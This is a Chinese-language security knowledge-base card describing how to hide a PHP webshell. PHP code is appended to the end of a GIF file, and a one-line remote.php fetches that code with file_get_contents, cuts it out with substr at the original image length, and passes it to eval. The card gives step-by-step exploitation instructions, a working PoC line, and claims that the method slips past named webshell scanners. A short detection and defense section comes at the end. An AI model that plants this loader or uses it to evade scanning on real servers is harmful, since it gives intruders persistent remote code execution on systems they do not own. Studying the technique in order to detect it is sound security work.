---
id: web-php-rce-webshell-gif-tail-append-substr-offset-remote-load
title: GIF 图片尾部追加 PHP 代码 + substr(原文件长度) 偏移跳过图片：eval(trim(substr(file_get_contents(".../k.gif"), 293930))) 远程图片马，绕 OpenRASP WEBDIR+ 等检测
type: scenario
domain: web
path: web/php/rce
technique: php-webshell-gif-tail-append-substr-offset-remote-load
tags:
- php
- webshell
- image-polyglot
- gif
- substr
- file-get-contents
- eval
- scanner-bypass
- remote-load
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-17'
updated: '2026-12-17'
verification:
  verified_by: V1349
  verified_at: '2026-12-17T08:10:04+08:00'
  notes: 已对照原文全文与图片核对：C32asm 十六进制模式打开 k.gif 并在底部追加 PHP 代码、状态栏文件长度 293930 bytes（图25/29）、remote.php 的 eval(trim(substr(file_get_contents(http://localhost/test/k.gif),293930)))（图27）、OpenRASP WEBDIR+ 检出 0/1（图28）、D盾只报 base64.php 4 级与 code4.php 1 级未见 remote.php（图29）、k.gif 240x240 正常显示、b374k eval 页 system(whoami) 回显 pc-2019hwl\administrator（图27），均与原文一致；无 CVE，未设 affected_versions。
url: /docs/web/php/rce/web-php-rce-webshell-gif-tail-append-substr-offset-remote-load/
draft: false
kb_aliases:
- GIF 图片马远程加载
- 图片尾部追加 PHP 代码
- substr 偏移读取图片马
- C32asm 追加代码
- eval substr file_get_contents gif
- 远程图片马
---

## 一句话结论

用 C32asm 以十六进制模式打开一张正常 GIF（原文 k.gif 文件长度 293930 字节），把 PHP 代码粘贴到文件底部保存——GIF 仍是合法图片、能正常显示；Web 目录里的 remote.php 只写一行 `eval(trim(substr(file_get_contents("http://localhost/test/k.gif"), 293930)));`，用 `substr` 从原图长度处偏移取到追加的代码再 `eval`，本机文件只有一行、远程是图片，原文测 OpenRASP WEBDIR+ 检出 0/1、D盾未报该文件（同目录旧文件仍被报）。

## 原理

- **图片尾部可以塞任意数据**：GIF 解析器只按块结构读图，文件尾（trailer `0x3B` 之后）追加的数据不影响图片显示；把 PHP 代码粘在图片底部，文件仍是合法 GIF。
- **substr 偏移把图片前缀跳过**：`file_get_contents("http://.../k.gif")` 读回整张图（图片字节 + 尾部代码），`substr($s, 293930)` 从偏移 293930 开始截——该数字就是原 GIF 的文件长度（C32asm 状态栏“文件长度: 293930 bytes”记下来），截出来正好是追加的 PHP 代码，`trim` 去空白后交 `eval`。
- **为什么要用 substr**：直接 `eval(file_get_contents(url))` 会把 GIF 的二进制头一起 eval，语法错误；substr 只取尾部代码，因此能把代码藏在图片里。
- **为什么能绕过**：本地 webshell（remote.php）只有一行 `eval(trim(substr(file_get_contents(...),N)))`，没有大马特征；大马源码藏在远端图片里，静态扫描只看本机文件；图片本身是合法 GIF。
- **原文测试**：OpenRASP WEBDIR+ 在线检测“扫描完成，检出 0 / 1”；D盾扫描只报同目录旧文件（base64.php 4 级 内嵌Eval后门、code4.php 1 级 变量函数:$base），未见 remote.php；原文称其他几家 WAF 也查杀不出。

## 触发条件

- PHP `allow_url_fopen=On`，`file_get_contents` 可读 http URL（可出网到放图片的服务器）。
- 能向 Web 目录写 webshell 文件（如 remote.php 一行）。
- 有一张 GIF/图片，并能用十六进制编辑器（如 C32asm）在尾部追加代码、记录原文件长度。
- 需要已知/可计算的原图长度（用于 substr 偏移）。

## 利用步骤

1. 准备一张正常 GIF（原文 k.gif，240x240，原文件长度 293930 字节）。
2. 用 C32asm 打开图片（十六进制模式），滚到文件底部，把大马 PHP 代码粘贴到图片底部并保存；记录状态栏的“文件长度”（原图长度）。
3. 把图片放到远程服务器（`http://.../k.gif`）。
4. 在 Web 目录写 `remote.php`：
   ```php
   <?php
   eval(trim(substr(file_get_contents("http://localhost/test/k.gif"), 293930)));
   ```
5. 访问 remote.php → 读 k.gif → substr 从 293930 取尾部代码 → eval，执行大马（原文动图里进入 b374k 的 eval 页面执行 `system('whoami')`）。

## PoC

```php
<?php
// 远程加载的 gif；293930 是刚才记录的文件长度
eval(trim(substr(file_get_contents("http://localhost/test/k.gif"), 293930)));
```

```text
C32asm 十六进制模式打开 k.gif → 滚到文件底部 → 粘贴 PHP 代码 → 保存
状态栏「文件长度: 293930 bytes」即 substr 偏移
```

## 变体与关联

- 同文卡：远程 txt 加载与 PACK/str_ireplace 变体见 [[web-php-rce-webshell-remote-load-file-get-contents-eval-shrink]]；函数名拆分/字符串函数免杀见 [[web-php-rce-webshell-string-func-dynamic-function-name-eval-bypass]]。
- 相关：PNG 尾部 IEND 之后附加木马的取证识别见 [[ctf-forensics-png-iend-appended-webshell-audit]]；图片尾部附加 shellcode 固定偏移读取见 [[pentest-c2-png-appended-shellcode-fixed-offset-lolbin-staged-injection]]。
- 变体：任意图片格式（GIF/PNG/JPG）尾部追加均可；偏移量可用原图 `filesize()` 得到（原文用 C32asm 手工记录）；`file_get_contents` 可换 `fopen`。
- 边界：`allow_url_fopen=Off` 失效；追加代码后的图片要能按原长度截取（需记录原图长度）。

## 检测与防御

- 检测：图片文件尾部出现 `<?php`/`eval`/`assert` 等代码（按图片 trailer 之后的内容判断）；Web 文件出现 `eval(trim(substr(file_get_contents(` 一行；对出网读图片的行为做审计。
- 防御：`allow_url_fopen=Off`、出网白名单；上传/Web 目录写文件监控；语义级 webshell 检测（不只看文件本体，看 `substr(file_get_contents(...))` 这类动态取码）。
